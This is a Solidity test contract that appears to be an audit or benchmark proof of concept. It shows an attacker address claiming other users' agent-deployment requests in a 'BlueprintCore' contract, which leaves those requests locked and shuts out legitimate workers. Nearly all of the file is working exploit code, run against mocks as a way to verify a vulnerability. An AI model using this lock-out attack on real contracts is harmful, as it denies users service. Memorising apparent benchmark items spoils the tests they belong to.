// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_108_L06_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant VICTIM1 = address(0x1001);
    address internal constant VICTIM2 = address(0x1002);
    address internal constant VICTIM3 = address(0x1003);

    function _fundAndApprove(address user, uint256 amount) private {
        mockToken.mint(user, amount);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 reqId)
    {
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(
            pid, proposal, address(0), "https://server.example", address(mockToken)
        );
    }

    function _claimData(bytes32 pid, bytes32 reqId) private pure returns (bytes memory) {
        return abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid, reqId));
    }

    function _setupDust() private returns (bytes32 pid1, bytes32 req1, bytes32 pid2, bytes32 req2) {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1); // dust cost
        _fundAndApprove(VICTIM1, 1000);
        _fundAndApprove(VICTIM2, 1000);
        pid1 = keccak256("dust-p1");
        pid2 = keccak256("dust-p2");
        req1 = _createRequest(VICTIM1, pid1, "proposal-1");
        req2 = _createRequest(VICTIM2, pid2, "proposal-2");
    }

    function _setupMax() private returns (bytes32 pid3, bytes32 req3) {
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18); // max cost
        _fundAndApprove(VICTIM3, 1000e18);
        pid3 = keccak256("max-p3");
        req3 = _createRequest(VICTIM3, pid3, "proposal-3");
    }

    function _assertLocked(bytes32 reqId) private view {
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "request not locked in Pickup");
        assertEq(w, ATTACKER, "request not locked by attacker");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        (bytes32 pid1, bytes32 req1, bytes32 pid2, bytes32 req2) = _setupDust();

        // Before attack: a legitimate worker claims a fresh dust request successfully.
        vm.prank(WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), _claimData(pid1, req1));
        assertTrue(okBefore, "legit claim before attack failed");

        // Max-cost regime request.
        (bytes32 pid3, bytes32 req3) = _setupMax();

        // Attack: malicious worker claims both the dust and max-cost requests.
        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);
        blueprint.submitDeploymentRequest(pid3, req3);
        vm.stopPrank();

        _assertLocked(req2);
        _assertLocked(req3);

        // After attack: legitimate worker cannot claim the fresh dust request anymore.
        vm.prank(WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), _claimData(pid2, req2));
        assertFalse(okAfter, "legit worker still able to claim after attacker lock");
    }
}
